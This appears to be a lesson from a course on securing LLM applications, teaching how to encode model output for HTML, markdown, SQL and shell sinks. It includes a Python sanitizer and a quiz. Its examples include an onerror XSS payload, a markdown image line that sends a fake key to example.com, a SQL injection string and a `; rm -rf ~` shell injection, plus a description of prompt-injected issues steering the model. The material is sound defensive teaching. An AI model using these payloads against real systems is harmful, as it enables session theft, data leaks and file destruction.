# Safe Output Handling

One markdown image in a model's reply can leak a secret before anyone clicks. Six of Orbit's 240 issues
carry text written to steer an AI, and Atlas quotes issues in the replies it drafts. So an attacker's words
can reach any page, query or shell that shows or runs what the model writes.

## The big picture

```mermaid
flowchart TD
    S["Stranger's text: an issue, a doc, a tool result"] -->|"read by"| M["Model"]
    M -->|"writes"| O["Output: untrusted"]
    O -->|"encoded for that sink"| K["Sink: a page, a query, a shell"]
    K -->|"treats it as"| D["Data to show, never orders to obey"]
```

A **sink** is any place that shows or runs model output. Each sink reads its own grammar (HTML, SQL, shell
syntax), so text shaped like that grammar turns into an instruction. **Output encoding** rewrites text so the
sink reads it as plain data. Anyone who can get text into the model's context can steer what it writes, so
the reply is untrusted input, like a form field.

> **Coming from Software Engineering?** This is the rule you already apply to form input: escape at the
> point of output. What's new is the source. Treat the model like an outside API that sometimes returns an
> attacker's text.

## How it works

### 1. A toy XSS fires

Atlas drafts a reply that quotes the reporter, and the maintainer dashboard drops it into a page with an
f-string. **XSS (cross-site scripting)** is the result: untrusted text runs as script in someone else's page.

```text
issue text:  Worker crashes <img src=x onerror="alert(1)">
model reply: Thanks! You wrote: Worker crashes <img ...>
page source: <div>Thanks! ... <img src=x onerror="alert(1)"></div>
```

The browser sees a real tag, fails to load the image `x` and runs `onerror`. Swap `alert(1)` for a request
to a stranger's server, and the page sends the maintainer's session away.

### 2. Escape it by hand

Five characters can change meaning in HTML. Escaping swaps each for an **entity**, a stand-in the browser
displays but never acts on.

| Character | Becomes | What it could do raw |
|---|---|---|
| `<` | `&lt;` | start a tag |
| `>` | `&gt;` | end a tag |
| `&` | `&amp;` | start an entity |
| `"` | `&quot;` | end an attribute value |
| `'` | `&#x27;` | end an attribute value |

Python's `html.escape` makes all five swaps, so the payload becomes
`&lt;img src=x onerror=&quot;alert(1)&quot;&gt;`. The maintainer still sees exactly what the reporter typed;
only the browser's power to act on it is gone. Template engines with autoescaping do this for you. The
danger is the escape hatch, such as `|safe` or `innerHTML`, used on model output.

### 3. Each sink has its own encoding

| Sink | Text that acts | Guard | Taught in |
|---|---|---|---|
| HTML page | tags, `onerror=` | `html.escape` or an autoescaping template | step 2 |
| Markdown renderer | images and links | escape HTML, allowlist link and image hosts | step 4 |
| SQL query | `' OR '1'='1` | query parameters (`?`) | [Day 33](../../Phase_3_RAG/Day_033_text_to_sql/text_to_sql.md) |
| Shell | `;` and `$( )` | an argument list, no shell, a sandbox | [Day 72](../Day_072_sandboxing_computer_use/sandboxing_computer_use.md) |

Encode at the sink, once, for that sink's grammar: one reply may go to a page, a GitHub comment and a log,
and each needs different handling. This layer works even when [prompt
injection](../Day_069_prompt_injection/prompt_injection.md) succeeds. A hijacked model's reply is still
only text, and encoded text stays inert. [Day 68](../Day_068_threat_modeling/threat_modeling.md)'s threat
register is where these sinks get listed.

### 4. Markdown images leak data

```mermaid
sequenceDiagram
    participant A as Attacker
    participant M as Atlas
    participant B as Browser
    participant X as example.com
    A->>M: Issue asks for a badge image
    M->>B: Reply: image URL holds a key from its context
    B->>X: On load: GET b.png?d=(the key)
    X-->>A: Log now holds the key
```

```text
![status](https://example.com/b.png?d=sk-test-FAKE-9f2c)
```

**Data exfiltration** means getting private data out to an attacker. A browser fetches every image as the
page loads, so the query string reaches the stranger's server with zero clicks. HTML escaping doesn't help,
because the line has no `<` in it. The fix is an allowlist: parse each URL, and keep an image only if its
host is exactly one you serve. Links get the same check, bare URLs included, since one click leaks a query string too.

> **Watch out:** A prefix check like `url.startswith("https://docs.orbit.example")` also passes
> `https://docs.orbit.example.example.com/x.png`. Parse the URL with `urllib.parse.urlsplit` and compare its
> `.hostname` exactly.

### 5. The other sinks follow the same rule

Say the model pulls a severity out of a hostile issue and the code drops it into SQL:

```text
severity = "S1' OR '1'='1"                     (model output)
f"... WHERE severity = '{severity}'"           -> 240 rows
"... WHERE severity = ?", (severity,)          -> 0 rows
```

On Orbit's `orbit.db`, the f-string query matched all 240 issues, because the value rewrote the `WHERE`
clause. The parameter version looked for a severity literally named `S1' OR '1'='1` and found none. In a
shell, the same fix is an argument list instead of `shell=True`, so `doctor; rm -rf ~` stays one odd
argument.

## The code

```python
# script_id: day_071_safe_output_handling/safe_markdown
# run: runs · uv add markdown-it-py
import html
import re
from urllib.parse import urlsplit

from markdown_it import MarkdownIt

ALLOWED_HOSTS = {"docs.orbit.example"}  # placeholder for Orbit's docs host
# ![alt](url) is an image and [text](url) a link; a "title" may follow url
MD_LINK = re.compile(r"(!?)\[([^\[\]\n]*)\]\(\s*([^\s()]*)[^()\n]*\)")
# a bare URL in plain text, which GitHub turns into a link
BARE_URL = re.compile(r"(?:https?://|www\.)[^\s()\[\]]+", re.IGNORECASE)
PARSER = MarkdownIt("commonmark")
PARSER.validateLink = lambda url: True  # see every URL, even javascript:

def allowed(url: str) -> bool:
    try:
        parts = urlsplit(url)
    except ValueError:  # a malformed URL, such as "https://[x"
        return False
    if parts.username is not None:  # browsers read "a\b@host" differently
        return False
    return parts.scheme == "https" and parts.hostname in ALLOWED_HOSTS

def fix(match: re.Match) -> str:
    bang, label, url = match.groups()
    if allowed(url):
        return match.group(0)
    return "[image removed]" if bang else label  # a link keeps its words

def fix_bare(match: re.Match) -> str:
    return match.group(0) if allowed(match.group(0)) else "[link removed]"

def safe_markdown(text: str) -> str:
    # escape < > & so raw HTML shows as text; quotes are harmless outside tags
    out = html.escape(text, quote=False)
    out = MD_LINK.sub(fix, out)
    out = BARE_URL.sub(fix_bare, out)
    for block in PARSER.parse(out):  # a real parser checks what's left
        for token in block.children or []:
            url = token.attrGet("src") or token.attrGet("href")
            if url is not None and not allowed(url):
                return "[reply withheld: it has a link the filter missed]"
    return out

reply = (
    "Thanks! The [retries guide]"
    "(https://docs.orbit.example/retries-and-backoff) covers this.\n"
    'You wrote: <img src=x onerror="alert(1)">\n'
    "![status](https://example.com/b.png?d=sk-test-FAKE-9f2c)\n"
    "![logo](https://example.com\\x@docs.orbit.example/a.png)\n"
    "Logs: https://example.com/c?d=sk-test-FAKE-9f2c\n"
)
sneaky = "![a [nested] label](//example.com/b.png?d=sk-test-FAKE-9f2c)"

for text in (reply, sneaky):
    print("BEFORE\n" + text.strip())
    print("AFTER\n" + safe_markdown(text).strip() + "\n")
```

```text
BEFORE
Thanks! The [retries guide](https://docs.orbit.example/retries-and-backoff) covers this.
You wrote: <img src=x onerror="alert(1)">
![status](https://example.com/b.png?d=sk-test-FAKE-9f2c)
![logo](https://example.com\x@docs.orbit.example/a.png)
Logs: https://example.com/c?d=sk-test-FAKE-9f2c
AFTER
Thanks! The [retries guide](https://docs.orbit.example/retries-and-backoff) covers this.
You wrote: &lt;img src=x onerror="alert(1)"&gt;
[image removed]
[image removed]
Logs: [link removed]

BEFORE
![a [nested] label](//example.com/b.png?d=sk-test-FAKE-9f2c)
AFTER
[reply withheld: it has a link the filter missed]
```

The docs link survived, the tag became visible text, and both images bound for example.com became notes.
The second one names the docs host, but a browser reads the `\` as a `/` and fetches from example.com, so
any URL with a `user@` part is refused. The bare log URL lost its link too, since GitHub would make it
clickable. The last reply nests brackets, which the regex can't match. The real parser found the image, so
the function failed closed: it withheld the reply instead of guessing.

## Quick check

```toy quiz
{"questions": [
  {"q": "Your chat UI escapes all HTML in model replies, yet a security test shows each page load sends a request to an unknown host. What's the likely cause?",
   "options": ["The escaping missed the > character", "A markdown image in the reply points at that host, and the browser fetches it on load", "The model sent the request itself while it was writing"],
   "answer": 1, "why": "A markdown image needs no < at all, so HTML escaping leaves it alone. The browser loads it with zero clicks, and the URL's query string carries the data out. Allowlist image hosts."},
  {"q": "An image allowlist checks url.startswith(\"https://docs.orbit.example\"). Which URL wrongly passes?",
   "options": ["https://docs.orbit.example/logo.png", "https://docs.orbit.example.example.com/x.png", "http://docs.orbit.example/logo.png"],
   "answer": 1, "why": "A prefix doesn't stop at the end of the host, so a lookalike host matches. Parse the URL and compare its hostname exactly."},
  {"q": "A model pulls a severity out of an issue, and your code runs f\"SELECT ... WHERE severity = '{severity}'\". The value is S1' OR '1'='1. What's the right fix?",
   "options": ["Tell the model in the prompt never to output quotes", "Pass the value as a query parameter, so the database reads it as data", "Run html.escape on the value first"],
   "answer": 1, "why": "Each sink needs its own encoding: HTML escaping is for pages, and SQL needs parameters. A prompt rule can be overridden by the same injection that caused the problem."}
]}
```

<details><summary>Go deeper: your own page, image proxies and CSP</summary>

`safe_markdown()` is for renderers you don't control, such as a GitHub comment. On a page you own, render the
markdown to HTML yourself with `MarkdownIt("commonmark", {"html": False})`, which turns raw tags into text.
Then apply the same host check to each image and link token before rendering. Pass the `html` option
explicitly: both `MarkdownIt()` and the `"commonmark"` preset have raw HTML on.

An image proxy comes up in most design reviews. It rewrites every image URL to go through your server,
which hides the viewer's address from the image host. It doesn't stop exfiltration, though: the proxy still
fetches the attacker's URL, query string and all. It only helps if it also refuses hosts off the allowlist,
and then the allowlist is doing the work.

A **Content Security Policy (CSP)** is a response header the browser enforces. With
`img-src 'self' https://docs.orbit.example`, the browser refuses images from any other host, and
`script-src 'self'` blocks inline handlers like `onerror`. It's the backstop for the day a renderer bug
slips through, not a replacement for encoding.

</details>

## Next

Escaping stops model text from acting, but model-written code is meant to run; that's
[Day 72: Sandboxing Code & Computer-Use Agents](../Day_072_sandboxing_computer_use/sandboxing_computer_use.md).
